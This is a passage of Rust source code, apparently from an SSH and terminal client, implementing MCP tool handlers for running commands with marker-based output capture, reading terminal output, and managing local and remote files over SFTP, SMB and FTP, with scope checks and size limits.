            item["profileId"] = json!(pid.get().to_string());
        }
        items.push(item);
        listed.insert(sid);
    }
    Ok(json!(items))
}

async fn read_terminal(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let sid = require_sid(state, args, ctx).await?;
    let tail = opt_u64(args, "tail")
        .map(|n| n as usize)
        .unwrap_or(READ_TAIL_DEFAULT)
        .clamp(1, READ_TAIL_MAX);
    let text = state.runtime.terminal_text(Some(sid)).await;
    let lines: Vec<&str> = text.lines().collect();
    let total = lines.len();
    let truncated = total > tail;
    let body = if truncated {
        lines[total - tail..].join("\n")
    } else {
        text
    };
    let mut out = json!({
        "sessionId": sid_string(sid),
        "name": session_name(state, sid),
        "tail": tail,
        "totalLines": total,
        "truncated": truncated,
        "text": body,
    });
    if body.is_empty() {
        out["message"] = json!("终端暂无输出（会话可能仍在建立，或 shell 未产生文本）");
    }
    Ok(out)
}

async fn send_input(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let sid = require_sid(state, args, ctx).await?;
    let data = arg_str(args, "data")?;
    commands::terminal_input_impl(state, &sid_string(sid), &data).await?;
    Ok(json!({ "sessionId": sid_string(sid), "bytes": data.len(), "message": "输入已发送" }))
}

// ─── run_command 的增量输出捕获 ─────────────────────────────────────────
//
// 旧实现轮询 `terminal_text`（只有可见网格）：长输出把 begin 标记滚出屏幕后，
// 永远匹配不到 begin/end，只能等超时且丢失退出码。现在改为订阅 EventBus 的
// TerminalOutput 原始字节流，增量累积并按标记提取，不依赖可见区域。

/// 去掉 ANSI CSI/OSC 控制序列的增量状态机（状态跨 chunk 保持）。
#[derive(Default)]
struct AnsiStripper {
    state: AnsiState,
}

#[derive(Default, Clone, Copy, PartialEq, Eq)]
enum AnsiState {
    #[default]
    Ground,
    Esc,
    Csi,
    Osc,
    /// OSC 内遇到 ESC，等待可能的 ST（ESC \）。
    OscEsc,
}

impl AnsiStripper {
    fn feed(&mut self, bytes: &[u8], out: &mut Vec<u8>) {
        for &b in bytes {
            match self.state {
                AnsiState::Ground => {
                    if b == 0x1b {
                        self.state = AnsiState::Esc;
                    } else {
                        // 普通字节（含中文 UTF-8、\r\n）原样保留。
                        out.push(b);
                    }
                }
                AnsiState::Esc => match b {
                    b'[' => self.state = AnsiState::Csi,
                    b']' => self.state = AnsiState::Osc,
                    // ESC + 单字节序列（ESC c / ESC ( 等）：到此结束。
                    _ => self.state = AnsiState::Ground,
                },
                AnsiState::Csi => {
                    // 参数/中间字节 0x20–0x3F，最终字节 0x40–0x7E。
                    if (0x40..=0x7e).contains(&b) {
                        self.state = AnsiState::Ground;
                    }
                }
                AnsiState::Osc => match b {
                    0x07 => self.state = AnsiState::Ground,
                    0x1b => self.state = AnsiState::OscEsc,
                    _ => {}
                },
                AnsiState::OscEsc => match b {
                    b'\\' => self.state = AnsiState::Ground,
                    0x1b => self.state = AnsiState::OscEsc,
                    _ => self.state = AnsiState::Osc,
                },
            }
        }
    }
}

fn rfind_bytes(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || haystack.len() < needle.len() {
        return None;
    }
    haystack.windows(needle.len()).rposition(|w| w == needle)
}

/// run_command 的增量输出捕获。
struct RunCapture {
    begin: Vec<u8>,
    end: Vec<u8>,
    stripper: AnsiStripper,
    /// 尚未见到 begin 的暂存（命令回显等），有上限。
    pre: Vec<u8>,
    /// begin 之后的输出尾部（滚动保留），保证内存有界。
    body: Vec<u8>,
    started: bool,
    /// body 保留上限（max_out + 余量，最终还会按 max_out 截断）。
    keep: usize,
    /// EventBus 因订阅者滞后而丢弃的事件数（只用于提示，不尝试重建）。
    lagged: u64,
}

impl RunCapture {
    fn new(begin: &str, end: &str, max_out: usize) -> Self {
        Self {
            begin: begin.as_bytes().to_vec(),
            end: end.as_bytes().to_vec(),
            stripper: AnsiStripper::default(),
            pre: Vec::new(),
            body: Vec::new(),
            started: false,
            keep: max_out.saturating_add(64 * 1024),
            lagged: 0,
        }
    }

    fn note_lagged(&mut self, skipped: u64) {
        self.lagged = self.lagged.saturating_add(skipped);
    }

    fn push(&mut self, chunk: &[u8]) {
        let mut clean = Vec::with_capacity(chunk.len());
        self.stripper.feed(chunk, &mut clean);
        if !self.started {
            self.pre.extend_from_slice(&clean);
            if let Some(pos) = rfind_bytes(&self.pre, &self.begin) {
                self.started = true;
                let mut tail = self.pre.split_off(pos);
                // body 只保留 begin 之后的输出。
                tail.drain(..self.begin.len());
                self.body = tail;
                self.pre.clear();
            } else if self.pre.len() > 64 * 1024 {
                // 未见到 begin 前只需保留尾部，避免无界增长。
                let cut = self.pre.len() - 64 * 1024;
                self.pre.drain(..cut);
            }
            return;
        }
        let old_len = self.body.len();
        self.body.extend_from_slice(&clean);
        // 命令回显里也会出现 begin：始终以最后一个 begin 为准，丢弃更早的回显。
        // 只需在新数据附近搜索（旧数据在加入时已经处理过），避免长输出 O(n²)。
        let search_from = old_len.saturating_sub(self.begin.len());
        if let Some(rel) = rfind_bytes(&self.body[search_from..], &self.begin) {
            let pos = search_from + rel;
            self.body.drain(..pos + self.begin.len());
        }
        if self.body.len() > self.keep {
            let cut = self.body.len() - self.keep;
            self.body.drain(..cut);
        }
    }

    /// 命令已结束：返回 begin…end 之间的输出与退出码。
    /// 只接受带数字退出码的 end 标记，避免把命令回显里的字面 `$?`/`!ERRORLEVEL!` 误判为结束。
    fn finished(&self) -> Option<(String, i32)> {
        if !self.started {
            return None;
        }
        let end = std::str::from_utf8(&self.end).ok()?;
        let body = String::from_utf8_lossy(&self.body);
        // 从尾部向前找：真正的 end 标记通常在最后，先命中即返回；
        // 回显行里的 end（后面不是数字退出码）会被跳过。
        let mut search_end = body.len();
        while let Some(idx) = body[..search_end].rfind(end) {
            let after = &body[idx + end.len()..];
            let after = after.strip_prefix(':').unwrap_or(after);
            let digits: String = after
                .chars()
                .take_while(|c| c.is_ascii_digit() || *c == '-')
                .collect();
            let rest = &after[digits.len()..];
            if let Ok(code) = digits.parse::<i32>() {
                if rest
                    .chars()
                    .next()
                    .map(|c| c.is_whitespace())
                    .unwrap_or(true)
                {
                    return Some((body[..idx].to_string(), code));
                }
            }
            if idx == 0 {
                break;
            }
            search_end = idx;
        }
        None
    }

    /// 当前捕获到的全文（超时/取消时返回给调用方）。
    fn snapshot(&self) -> String {
        let mut all = Vec::with_capacity(self.pre.len() + self.body.len());
        all.extend_from_slice(&self.pre);
        all.extend_from_slice(&self.body);
        String::from_utf8_lossy(&all).to_string()
    }
}

/// 命令执行：用唯一 begin/end 哨兵标记界定输出，附带超时与输出上限。
///
/// 输出从 EventBus 的原始终端流增量捕获（不依赖可见网格），因此长输出把
/// 标记滚出屏幕后仍能拿到退出码。
///
/// 已知限制：假定 shell 语法为 POSIX（SSH / Unix 本地会话）；Windows 本地会话
/// 走 cmd.exe 包装。PowerShell 等非 POSIX shell 请用 send_input。
async fn run_command(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let command = arg_str(args, "command")?;
    if command.contains('\r') || command.contains('\n') {
        return Err("command 不能包含换行：一次只执行一条命令；多条请用 send_input".into());
    }
    let sid = require_sid(state, args, ctx).await?;
    let timeout = Duration::from_millis(
        opt_u64(args, "timeoutMs")
            .unwrap_or(RUN_TIMEOUT_DEFAULT_MS)
            .clamp(1_000, RUN_TIMEOUT_MAX_MS),
    );
    let max_out = opt_u64(args, "maxOutputBytes")
        .map(|n| n as usize)
        .unwrap_or(RUN_OUTPUT_DEFAULT)
        .clamp(1024, RUN_OUTPUT_MAX);

    let seq = RUN_SEQ.fetch_add(1, Ordering::Relaxed);
    let begin = format!("__JSH_B_{}_{}__", std::process::id(), seq);
    let end = format!("__JSH_E_{}_{}__", std::process::id(), seq);
    let is_cmd = cfg!(windows)
        && profile_of(state, sid)
            .map(|p| p.protocol == Protocol::Local)
            .unwrap_or(false);
    let wrapped = if is_cmd {
        format!("cmd /v:on /c \"echo {begin} & {command} & echo {end}:!ERRORLEVEL!\"\r")
    } else {
        format!("echo {begin}; {command}; echo {end}:$?\r")
    };
    // 先订阅再写入：命令回显与随后所有输出都进入捕获流。
    let mut rx = state.bus.subscribe();
    commands::terminal_input_impl(state, &sid_string(sid), &wrapped).await?;

    let mut deadline = Instant::now() + timeout;
    let mut capture = RunCapture::new(&begin, &end, max_out);
    loop {
        // 100ms 无事件就回来检查取消 / 超时；有事件时连续消费不丢数据。
        match tokio::time::timeout(Duration::from_millis(100), rx.recv()).await {
            Ok(Ok(Event::TerminalOutput { session_id, chunk })) if session_id == sid => {
                capture.push(&chunk);
            }
            Ok(Ok(_)) => {}
            Ok(Err(tokio::sync::broadcast::error::RecvError::Lagged(n))) => {
                capture.note_lagged(n);
            }
            Ok(Err(tokio::sync::broadcast::error::RecvError::Closed)) => {
                // 总线已关闭：不会再有输出。按超时路径收尾，
                // 否则 recv 会立刻反复返回 Closed，忙等到截止时间。
                deadline = Instant::now();
            }
            Err(_) => {}
        }
        if let Some((body, code)) = capture.finished() {
            let (output, truncated) =
                cap_output(body.trim_matches(|c| c == '\r' || c == '\n'), max_out);
            return Ok(json!({
                "sessionId": sid_string(sid),
                "command": command,
                "exitCode": code,
                "timedOut": false,
                "truncated": truncated,
                "output": output,
            }));
        }
        if ctx.cancel.is_cancelled() {
            return Err("调用已取消（notifications/cancelled）".into());
        }
        if Instant::now() >= deadline {
            let text = capture.snapshot();
            let text = if text.is_empty() {
                state.runtime.terminal_text(Some(sid)).await
            } else {
                text
            };
            let (output, truncated) = cap_output(&text, max_out);
            let mut out = json!({
                "sessionId": sid_string(sid),
                "command": command,
                "exitCode": Value::Null,
                "timedOut": true,
                "truncated": truncated,
                "output": output,
                "hint": "命令可能仍在运行或等待输入：可用 send_input 发送 Ctrl+C（\\u0003）或回车；交互式全屏程序（vim/top）不保证可用。",
            });
            if capture.lagged > 0 {
                out["laggedEvents"] = json!(capture.lagged);
                out["hint"] = json!(format!(
                    "EventBus 丢弃了 {} 个事件（订阅者滞后），输出可能不完整；可减小命令输出量后重试。",
                    capture.lagged
                ));
            }
            return Ok(out);
        }
    }
}

/// 从一次性文本中提取最近一次 begin…end 之间的输出与退出码（测试/兼容入口）。
#[cfg(test)]
fn extract_run(text: &str, begin: &str, end: &str) -> Option<(String, i32)> {
    let mut capture = RunCapture::new(begin, end, usize::MAX / 2);
    capture.push(text.as_bytes());
    capture.finished()
}

fn resize_terminal(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let sid = arg_str(args, "sid")?;
    let parsed = parse_sid(&sid)?;
    check_session_scope(state, parsed, ctx)?;
    let cols = arg_u64(args, "cols")?.clamp(1, 1000) as u16;
    let rows = arg_u64(args, "rows")?.clamp(1, 1000) as u16;
    commands::resize_terminal_impl(state, &sid, cols, rows);
    Ok(json!({ "sid": sid, "cols": cols, "rows": rows }))
}

// ─── 文件 ───────────────────────────────────────────────────────────────

/// 解析文件操作目标：显式 sid 的会话后端（SFTP/SMB）或本机。
enum FileTarget {
    /// 远程会话（SFTP 或 SMB）。
    Session(SessionId),
    /// 本机文件系统。
    Local,
}

/// 判断路径是否明显为 Windows 本机盘符或 UNC 路径（如 `C:\...`、`D:/...`、`\\?\...`），
/// 防止未传 sid 时误把本机路径路由到远端 Linux SFTP（拼出 `/root/D:\...`）。
fn looks_like_windows_local_path(path: &str) -> bool {
    let bytes = path.as_bytes();
    (bytes.len() >= 3
        && bytes[0].is_ascii_alphabetic()
        && bytes[1] == b':'
        && (bytes[2] == b'\\' || bytes[2] == b'/'))
        || path.starts_with(r"\\?\")
        || path.starts_with(r"\\.\")
}

fn file_target(state: &AppState, args: &Value, ctx: &CallContext) -> Result<FileTarget, String> {
    match optional_sid(args)? {
        Some(raw) if raw.eq_ignore_ascii_case("local") => Ok(FileTarget::Local),
        Some(raw) => {
            let sid = parse_sid(&raw)?;
            let known = state
                .runtime
                .sessions_snapshot()
                .iter()
                .any(|s| s.id == sid)
                || state.smb_sessions.contains_key(&sid)
                || state.ftp_sessions.contains_key(&sid);
            if !known {
                return Err(format!("会话 {raw} 不存在或已关闭；用 list_sessions 查看"));
            }
            // 标签授权必须覆盖文件工具：否则 `--mcp-allow tag:prod` 仍能读写 dev 会话的文件。
            check_session_scope(state, sid, ctx)?;
            Ok(FileTarget::Session(sid))
        }
        None => {
            // 未传 sid 且路径明显是 Windows 本机盘符路径时，直接走本机（避免误写远端 `/root/D:\...`）。
            if let Some(p) = opt_str(args, "path").or_else(|| opt_str(args, "from")) {
                if looks_like_windows_local_path(&p) {
                    return Ok(FileTarget::Local);
                }
            }
            // 未显式给 sid：只回退到 MCP 自己的会话（不回退到操作员 GUI 活动会话）；
            // 没有 MCP 会话或该会话不具备文件后端时操作本机目录。
            let active = state.runtime.mcp_active_session_id();
            if let Some(sid) = active {
                if state.runtime.has_sftp(sid)
                    || state.smb_sessions.contains_key(&sid)
                    || state.ftp_sessions.contains_key(&sid)
                {
                    check_session_scope(state, sid, ctx)?;
                    return Ok(FileTarget::Session(sid));
                }
            }
            Ok(FileTarget::Local)
        }
    }
}

/// FTP 会话句柄（若该 sid 是 FTP）；文件工具在 FTP 上走同一 FtpSession。
fn ftp_handle(
    state: &AppState,
    sid: SessionId,
) -> Option<std::sync::Arc<tokio::sync::Mutex<jsh_ftp::FtpSession>>> {
    state.ftp_sessions.get(&sid).map(|e| e.value().clone())
}

/// 会话文件后端：SMB / SFTP（FTP 由 [`ftp_handle`] 单独处理）。
async fn remote_fs(
    state: &AppState,
    sid: SessionId,
) -> Result<Option<std::sync::Arc<jsh_sftp::SftpFileSystem>>, String> {
    if state.smb_sessions.contains_key(&sid) {
        return Ok(None); // SMB 走 smb_*_inner
    }
    if state.ftp_sessions.contains_key(&sid) {
        return Err(
            "该工具暂不支持 FTP 会话；可用 list_directory / read_file / write_file / stat_path / delete_path / upload_file / download_file"
                .into(),
        );
    }
    state
        .runtime
        .ensure_sftp(sid)
        .await
        .map(Some)
        .ok_or_else(|| "该会话没有可用的文件后端（SFTP/SMB/FTP）；本地会话请省略 sid".to_string())
}

async fn list_directory(
    state: &AppState,
    args: &Value,
    ctx: &CallContext,
) -> Result<Value, String> {
    let path = opt_str(args, "path").unwrap_or_else(|| "/".into());
    validate_param(&path, "path")?;
    match file_target(state, args, ctx)? {
        FileTarget::Local => {
            let local_path = check_local_path(state, ctx, &path)?;
            let local_str = local_path.to_string_lossy().to_string();
            let entries = commands::read_local_dir(local_str.clone())
                .map_err(|e| format!("读取本地目录失败: {e}"))?;
            Ok(json!({ "path": local_str, "source": "local", "entries": entries }))
        }
        FileTarget::Session(sid) => {
            if state.smb_sessions.contains_key(&sid) {
                let dto =
                    crate::smb::smb_list_dir_inner(state, sid.get().to_string(), path.clone())
                        .await?;
                return serde_json::to_value(dto).map_err(|e| e.to_string());
            }
            if let Some(session) = ftp_handle(state, sid) {
                let mut s = session.lock().await;
                let entries = s.list_dir(Some(&path)).await.map_err(|e| e.to_string())?;
                let items: Vec<Value> = entries
                    .iter()
                    .map(|e| {
                        json!({
                            "name": e.name,
                            "isDir": e.kind == jsh_ftp::FtpEntryType::Dir,
                            "size": e.size,
                            "type": match e.kind {
                                jsh_ftp::FtpEntryType::File => "file",
                                jsh_ftp::FtpEntryType::Dir => "dir",
                                jsh_ftp::FtpEntryType::Symlink => "link",
                                jsh_ftp::FtpEntryType::Other => "other",
                            },
                            "linkTarget": e.link_target,
                            "modified": e.modified,
                        })
                    })
                    .collect();
                return Ok(
                    json!({ "path": path, "sid": sid_string(sid), "source": "ftp", "entries": items }),
                );
            }
            let fs = remote_fs(state, sid)
                .await?
                .ok_or_else(|| "该会话没有 SFTP 文件后端；本地会话请省略 sid".to_string())?;
            let entries = fs.readdir(&path).await.map_err(|e| e.to_string())?;
            Ok(
                json!({ "path": path, "sid": sid_string(sid), "source": "sftp", "entries": entries }),
            )
        }
    }
}

async fn stat_path(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let path = arg_str(args, "path")?;
    validate_param(&path, "path")?;
    match file_target(state, args, ctx)? {
        FileTarget::Local => {
            commands::validate_local_path(&path)?;
            let local_path = check_local_path(state, ctx, &path)?;
            let local_str = local_path.to_string_lossy().to_string();
            let meta = std::fs::metadata(&local_path)
                .map_err(|e| format!("读取文件信息失败: {e}"))?;
            Ok(json!({
                "path": local_str, "source": "local",
                "isDir": meta.is_dir(), "size": meta.len(),
                "modified": meta.modified().ok().map(|t| chrono::DateTime::<chrono::Utc>::from(t).to_rfc3339()),
            }))
        }
        FileTarget::Session(sid) => {
            if let Some(session) = ftp_handle(state, sid) {
                let mut s = session.lock().await;
                if let Some(size) = s.file_size(&path).await {
                    return Ok(json!({
                        "path": path, "sid": sid_string(sid), "source": "ftp",
                        "isDir": false, "size": size,
                    }));
                }
                // SIZE 失败（目录或服务器不支持）：退回列目录判断是否为目录。
                match s.list_dir(Some(&path)).await {
                    Ok(entries) => {
                        return Ok(json!({
                            "path": path, "sid": sid_string(sid), "source": "ftp",
                            "isDir": true, "entries": entries.len(),
                        }))
                    }
                    Err(e) => {
                        return Err(format!("无法查询 FTP 路径属性（SIZE 与列目录均失败）: {e}"))
                    }
                }
            }
            if state.smb_sessions.contains_key(&sid) {
                let st = crate::smb::smb_stat_inner(state, sid, &path).await?;
                return Ok(json!({
                    "path": path,
                    "sid": sid_string(sid),
                    "source": "smb",
                    "isDir": st.is_dir,
                    "isLink": st.is_link,
                    "size": st.size,
                }));
            }
            let fs = remote_fs(state, sid)
                .await?
                .ok_or_else(|| "该会话没有 SFTP 文件后端；本地会话请省略 sid".to_string())?;
            let meta = fs.stat(&path).await.map_err(|e| e.to_string())?;
            Ok(json!({
                "path": meta.path, "sid": sid_string(sid), "source": "sftp",
                "isDir": meta.is_dir, "size": meta.size, "permissions": meta.permissions,
            }))
        }
    }
}

async fn read_file(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let path = arg_str(args, "path")?;
    validate_param(&path, "path")?;
    let max = opt_u64(args, "maxBytes")
        .unwrap_or(READ_FILE_DEFAULT)
        .clamp(1024, READ_FILE_MAX);
    match file_target(state, args, ctx)? {
        FileTarget::Local => {
            commands::validate_local_path(&path)?;
            let local_path = check_local_path(state, ctx, &path)?;
            let local_str = local_path.to_string_lossy().to_string();
            let meta = std::fs::metadata(&local_path)
                .map_err(|e| format!("读取文件信息失败: {e}"))?;
            if meta.is_dir() {
                return Err(format!("{local_str} 是目录；请用 list_directory"));
            }
            if meta.len() > max {
                return Err(format!(
                    "文件 {} 字节超过上限 {max}；可提高 maxBytes（最大 {READ_FILE_MAX}）",
                    meta.len()
                ));
            }
            let bytes = std::fs::read(&local_path).map_err(|e| format!("读取文件失败: {e}"))?;
            let content = String::from_utf8(bytes)
                .map_err(|_| "文件不是 UTF-8 文本（二进制文件不支持读取）".to_string())?;
            Ok(json!({ "path": local_str, "source": "local", "size": meta.len(), "content": content }))
        }
        FileTarget::Session(sid) => {
            if let Some(session) = ftp_handle(state, sid) {
                let mut s = session.lock().await;
                // 有 SIZE 先预检，避免无界下载；没有 SIZE 时下载后二次校验。
                let announced = s.file_size(&path).await;
                if let Some(size) = announced {
                    if size > max {
                        return Err(format!(
                            "文件 {size} 字节超过上限 {max}；可提高 maxBytes（最大 {READ_FILE_MAX}）"
                        ));
                    }
                }
                let bytes = s.read_file(&path).await.map_err(|e| e.to_string())?;
                if bytes.len() as u64 > max {
                    return Err(format!(
                        "文件 {} 字节超过上限 {max}；可提高 maxBytes（最大 {READ_FILE_MAX}）",
                        bytes.len()
                    ));
                }
                let content = String::from_utf8(bytes)
                    .map_err(|_| "文件不是 UTF-8 文本（二进制文件不支持读取）".to_string())?;
                return Ok(json!({
                    "path": path, "sid": sid_string(sid), "source": "ftp",
                    "size": announced.unwrap_or(content.len() as u64), "content": content,
                }));
            }
            if state.smb_sessions.contains_key(&sid) {
                let dto = commands::read_remote_file_impl(state, &sid_string(sid), &path).await?;
                if dto.size > max {
                    return Err(format!(
                        "文件 {} 字节超过上限 {max}；可提高 maxBytes（最大 {READ_FILE_MAX}）",
                        dto.size
                    ));
                }
                return Ok(json!({
                    "path": path, "sid": sid_string(sid), "source": "smb",
                    "size": dto.size, "binary": dto.binary, "content": dto.content,
                }));
            }
            let fs = remote_fs(state, sid)
                .await?
                .ok_or_else(|| "该会话没有 SFTP 文件后端；本地会话请省略 sid".to_string())?;
            let meta = fs.stat(&path).await.map_err(|e| e.to_string())?;
            if meta.is_dir {
                return Err(format!("{path} 是目录；请用 list_directory"));
            }
            if meta.size > max {
                return Err(format!(
                    "文件 {} 字节超过上限 {max}；可提高 maxBytes（最大 {READ_FILE_MAX}）",
                    meta.size
                ));
            }
            let bytes = fs
                .read(&path, 0, max as usize)
                .await
                .map_err(|e| e.to_string())?;
            let content = String::from_utf8(bytes)
                .map_err(|_| "文件不是 UTF-8 文本（二进制文件不支持读取）".to_string())?;
            Ok(json!({
                "path": path, "sid": sid_string(sid), "source": "sftp",
                "size": meta.size, "content": content,
            }))
        }
    }
}

async fn write_file(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let path = arg_str(args, "path")?;
    validate_param(&path, "path")?;
    let content = args
        .get("content")
        .and_then(Value::as_str)
        .ok_or_else(|| "缺少参数 content（字符串）".to_string())?;
    if content.len() > WRITE_FILE_MAX {
        return Err(format!(
            "内容 {} 字节超过上限 {WRITE_FILE_MAX}；请分块写入",
            content.len()
        ));
    }
    match file_target(state, args, ctx)? {
        FileTarget::Local => {
            commands::validate_local_path(&path)?;
            let local_path = check_local_path(state, ctx, &path)?;
            let local_str = local_path.to_string_lossy().to_string();
            std::fs::write(&local_path, content.as_bytes())
                .map_err(|e| format!("保存失败: {e}"))?;
            Ok(json!({ "path": local_str, "source": "local", "bytes": content.len() }))
        }
        FileTarget::Session(sid) => {
            if let Some(session) = ftp_handle(state, sid) {
                let mut s = session.lock().await;
                s.write_file(&path, content.as_bytes())
                    .await
                    .map_err(|e| e.to_string())?;
                return Ok(json!({
                    "path": path, "sid": sid_string(sid), "source": "ftp",
                    "bytes": content.len(),
                }));
            }
            commands::write_remote_file_impl(state, &sid_string(sid), &path, content).await?;
            Ok(json!({ "path": path, "sid": sid_string(sid), "bytes": content.len() }))
        }
    }
}

async fn make_directory(
    state: &AppState,
    args: &Value,
    ctx: &CallContext,
) -> Result<Value, String> {
    let path = arg_str(args, "path")?;
    validate_param(&path, "path")?;
    match file_target(state, args, ctx)? {
        FileTarget::Local => {
            commands::validate_local_path(&path)?;
            let local_path = check_local_path(state, ctx, &path)?;
            let local_str = local_path.to_string_lossy().to_string();
            std::fs::create_dir(&local_path).map_err(|e| format!("新建目录失败: {e}"))?;
            Ok(json!({ "path": local_str, "source": "local", "created": true }))
        }
        FileTarget::Session(sid) => {
            if state.smb_sessions.contains_key(&sid) {
                crate::smb::smb_mkdir_impl(state, sid.get().to_string(), path.clone()).await?;
                return Ok(json!({ "path": path, "sid": sid_string(sid), "created": true }));
            }
            let fs = remote_fs(state, sid)
                .await?
                .ok_or_else(|| "该会话没有 SFTP 文件后端；本地会话请省略 sid".to_string())?;
            fs.mkdir(&path).await.map_err(|e| e.to_string())?;
            Ok(json!({ "path": path, "sid": sid_string(sid), "created": true }))
        }
    }
}

async fn rename_path(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let from = arg_str(args, "from")?;
    let to = arg_str(args, "to")?;
    validate_param(&from, "from")?;
    validate_param(&to, "to")?;
    match file_target(state, args, ctx)? {
        FileTarget::Local => {
            commands::validate_local_path(&from)?;
            commands::validate_local_path(&to)?;
            let from_path = check_local_path(state, ctx, &from)?;
            let to_path = check_local_path(state, ctx, &to)?;
            std::fs::rename(&from_path, &to_path).map_err(|e| format!("重命名失败: {e}"))?;
            Ok(json!({
                "from": from_path.to_string_lossy(),
                "to": to_path.to_string_lossy(),
                "source": "local"
            }))
        }
        FileTarget::Session(sid) => {
            if state.smb_sessions.contains_key(&sid) {
                crate::smb::smb_rename_impl(state, sid.get().to_string(), from.clone(), to.clone())
                    .await?;
                return Ok(json!({ "from": from, "to": to, "sid": sid_string(sid) }));
            }
            let fs = remote_fs(state, sid)
                .await?
                .ok_or_else(|| "该会话没有 SFTP 文件后端；本地会话请省略 sid".to_string())?;
            fs.rename(&from, &to).await.map_err(|e| e.to_string())?;
            Ok(json!({ "from": from, "to": to, "sid": sid_string(sid) }))
        }
    }
}

async fn delete_path(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let path = arg_str(args, "path")?;
    validate_param(&path, "path")?;
    match file_target(state, args, ctx)? {
        FileTarget::Local => {
            commands::validate_local_path(&path)?;
            let local_path = check_local_path(state, ctx, &path)?;
            remove_local_path_safe(&local_path)?;
            Ok(json!({
                "path": local_path.to_string_lossy(),
                "source": "local",
                "deleted": true
            }))
        }
        FileTarget::Session(sid) => {
            if state.smb_sessions.contains_key(&sid) {
                crate::smb::smb_remove_impl(state, sid.get().to_string(), path.clone()).await?;
                return Ok(json!({ "path": path, "sid": sid_string(sid), "deleted": true }));
            }
            if let Some(session) = ftp_handle(state, sid) {
                // FTP 目录删除是递归的（列目录 + DELE + RMD），与文件面板同一实现。
                let mut s = session.lock().await;
                let report = s.remove_tree(&path).await.map_err(|e| e.to_string())?;
                return Ok(json!({
                    "path": path, "sid": sid_string(sid), "deleted": true,
                    "files": report.files, "directories": report.directories,
                }));
            }
            let fs = remote_fs(state, sid)
                .await?
                .ok_or_else(|| "该会话没有 SFTP 文件后端；本地会话请省略 sid".to_string())?;
            fs.remove(&path).await.map_err(|e| e.to_string())?;
            Ok(json!({ "path": path, "sid": sid_string(sid), "deleted": true }))
        }
    }
}

async fn upload_file(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let raw_sid = arg_str(args, "sid")?;
    let sid = parse_sid(&raw_sid)?;
    let local = arg_str(args, "localPath")?;
    let local_path = check_local_path(state, ctx, &local)?;
    let local = local_path.to_string_lossy().to_string();
    let remote_dir = arg_str(args, "remoteDir")?;
    validate_param(&remote_dir, "remoteDir")?;
    let name = local_path
        .file_name()
        .and_then(|n| n.to_str())
        .ok_or("无效的本地文件路径")?
        .to_string();
    let remote = join_remote(&remote_dir, &name);
    // FTP 会话：直接在既有 FtpSession 上流式上传（与文件面板同一续传语义）。
    if let Some(session) = ftp_handle(state, sid) {
        let meta = tokio::fs::metadata(&local)
            .await
            .map_err(|e| format!("读取本地文件信息失败: {e}"))?;
        if !meta.is_file() {
            return Err("上传源不是普通文件（FTP 目录请用 GUI 的目录上传）".into());
        }
        let mut s = session.lock().await;
        let mut progress = |_done: u64, _total: u64| {};
        let out = tokio::time::timeout(
            TRANSFER_TIMEOUT,
            s.upload_file_streaming(std::path::Path::new(&local), &remote, true, &mut progress),
        )
        .await
        .map_err(|_| format!("FTP 上传超时（{} 秒）", TRANSFER_TIMEOUT.as_secs()))?
        .map_err(|e| e.to_string())?;
        let mode = match out.mode {
            jsh_ftp::UploadResumeMode::Full => "full",
            jsh_ftp::UploadResumeMode::Append => "append",
            jsh_ftp::UploadResumeMode::Rest => "rest",
            jsh_ftp::UploadResumeMode::AlreadyComplete => "complete",
        };
        return Ok(json!({
            "state": "completed", "sid": raw_sid, "source": "ftp",
            "localPath": local, "remotePath": remote,
            "mode": mode, "bytes": out.bytes,
        }));
    }
    if state.smb_sessions.contains_key(&sid) {
        let out = crate::smb::smb_upload_file_impl(
            state,
            sid.get().to_string(),
            local.clone(),
            remote.clone(),
            None,
        )
        .await?;
        return Ok(json!({
            "state": "completed", "sid": raw_sid, "source": "smb",
            "localPath": local, "remotePath": remote,
            "bytes": out.bytes,
        }));
    }
    if state.runtime.ensure_sftp(sid).await.is_none() {
        return Err(format!(
            "会话 {raw_sid} 没有可用的传输后端（支持 SFTP / FTP / SMB）"
        ));
    }
    let (id, mut rx) = commands::enqueue_transfer(
        state,
        sid,
        jsh_core::TransferDirection::Upload,
        remote.clone(),
        std::path::PathBuf::from(&local),
    )
    .await?;
    commands::wait_transfer_terminal(&mut rx, id, TRANSFER_TIMEOUT).await?;
    Ok(json!({
        "transferId": id.get().to_string(), "state": "completed",
        "sid": raw_sid, "localPath": local, "remotePath": remote,
    }))
}

async fn download_file(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let raw_sid = arg_str(args, "sid")?;
    let sid = parse_sid(&raw_sid)?;
    let remote = arg_str(args, "remotePath")?;
    validate_param(&remote, "remotePath")?;
    let local = arg_str(args, "localPath")?;
    let local_path = check_local_path(state, ctx, &local)?;
    let local = local_path.to_string_lossy().to_string();
    // FTP 会话：流式写盘（同名文件按长度续传，服务器拒绝 REST 时回退全量）。
    if let Some(session) = ftp_handle(state, sid) {
        let mut s = session.lock().await;
        let mut progress = |_done: u64, _total: u64| {};
        let out = tokio::time::timeout(
            TRANSFER_TIMEOUT,
            s.download_file_streaming(&remote, std::path::Path::new(&local), true, &mut progress),
        )
        .await
        .map_err(|_| format!("FTP 下载超时（{} 秒）", TRANSFER_TIMEOUT.as_secs()))?
        .map_err(|e| e.to_string())?;
        return Ok(json!({
            "state": "completed", "sid": raw_sid, "source": "ftp",
            "remotePath": remote, "localPath": local,
            "resumedFrom": out.resumed_from, "restFallback": out.rest_fallback,
            "bytes": out.bytes,
        }));
    }
    if state.smb_sessions.contains_key(&sid) {
        let out = crate::smb::smb_download_file_impl(
            state,
            sid.get().to_string(),
            remote.clone(),
            local.clone(),
            None,
        )
        .await?;
        return Ok(json!({
            "state": "completed", "sid": raw_sid, "source": "smb",
            "remotePath": remote, "localPath": local,
            "bytes": out.bytes,
        }));
    }
    if state.runtime.ensure_sftp(sid).await.is_none() {
        return Err(format!(
